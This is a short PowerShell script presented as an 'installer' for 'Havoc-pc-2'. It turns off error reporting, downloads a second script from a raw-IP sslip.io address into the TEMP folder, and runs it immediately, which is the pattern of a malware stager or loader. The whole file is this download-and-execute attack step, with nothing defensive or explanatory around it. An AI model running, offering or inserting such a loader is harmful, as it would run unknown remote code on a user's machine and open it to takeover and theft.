# Havoc-pc-2 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Havoc-pc-2 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Havoc-pc-2.ps1' -OutFile $p
& $p
